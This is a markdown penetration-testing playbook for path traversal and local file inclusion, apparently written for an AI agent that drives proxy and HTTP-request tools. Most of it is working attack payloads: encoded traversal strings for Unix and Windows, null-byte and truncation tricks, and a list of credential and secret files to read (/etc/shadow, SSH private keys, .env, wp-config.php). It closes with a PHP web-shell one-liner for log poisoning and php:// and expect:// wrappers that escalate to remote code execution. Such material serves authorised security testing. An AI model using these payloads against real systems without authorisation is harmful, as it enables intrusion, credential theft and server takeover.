# Path Traversal Testing

Test for directory traversal and local file inclusion.

## Identify Entry Points
Use `get_proxy_http_history_regex`:
```
file=|path=|folder=|directory=|doc=|download=
load=|read=|include=|template=|module=|theme=
page=|view=|style=|lang=|locale=
```

## Testing Payloads

### Step 1: Unix Traversal
Send via `send_http1_request`:

```bash
/etc/passwd
../../../etc/passwd
../../../../../../etc/passwd
....//....//....//etc/passwd
..%2f..%2f..%2fetc%2fpasswd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
```

### Step 2: Windows Traversal
```bash
..\..\..\windows\win.ini
..%5c..%5c..%5cwindows%5cwin.ini
....\/....\/....\/windows\/win.ini
/../../windows/win.ini
C:\windows\win.ini
```

### Step 3: Encoded Variants
| Encoding | Example |
|----------|---------|
| URL encode | `..%2f..%2f..%2f` |
| Double URL | `..%252f..%252f..%252f` |
| UTF-8 | `..%c0%ae..%c0%ae..%c0%ae` |
| Unicode | `..%u2215..%u2215..%u2215` |
| Mixed | `..%2f..%5c..%2f` |

### Step 4: Null Byte (legacy PHP <5.3)
```bash
../../../etc/passwd%00.jpg
../../../etc/passwd\0.jpg
```

### Step 5: Path Truncation (Windows)
```bash
..\..\..\..\..\..\..\..\..\..\..\..\..\windows\win.ini.......BIG
..\..\..\..\..\..\..\..\..\..\..\..\..\windows\win.ini%00
```

## Probe Files by Platform

### Linux
```
/etc/passwd
/etc/shadow
/etc/hostname
/etc/issue
/proc/self/environ
/proc/self/cmdline
/var/log/apache2/access.log
/home/user/.bash_history
/root/.ssh/id_rsa
```

### Windows
```
C:\Windows\win.ini
C:\Windows\System32\drivers\etc\hosts
C:\inetpub\wwwroot\web.config
C:\xampp\htdocs\index.php
C:\Program Files\Apache\conf\httpd.conf
```

### Application-Specific
| App | File |
|-----|------|
| Tomcat | `WEB-INF/web.xml` |
| Spring Boot | `application.properties` |
| Laravel | `.env` |
| Django | `settings.py` |
| Rails | `config/database.yml` |
| WordPress | `wp-config.php` |

## LFI to RCE

### Log Poisoning
If you can include server logs:
1. Send request with `<?php system($_GET['c']);?>` in User-Agent or other logged field
2. Include `/var/log/apache2/access.log?c=id`

### PHP Wrappers
```
php://filter/convert.base64-encode/resource=index.php
php://filter/read=/resource=index.php
php://input (POST: <?php system('id');?>)
expect://id
```

### /proc/self (Linux)
```
/proc/self/fd/0  (stdin)
/proc/self/fd/1  (stdout)
/proc/self/environ
```

## Response Analysis
- `/etc/passwd` content → confirmed traversal
- Source code in response → LFI
- PHP wrapper base64 output → decode with `base64_decode`
- Error exposing absolute paths → enumeration leads
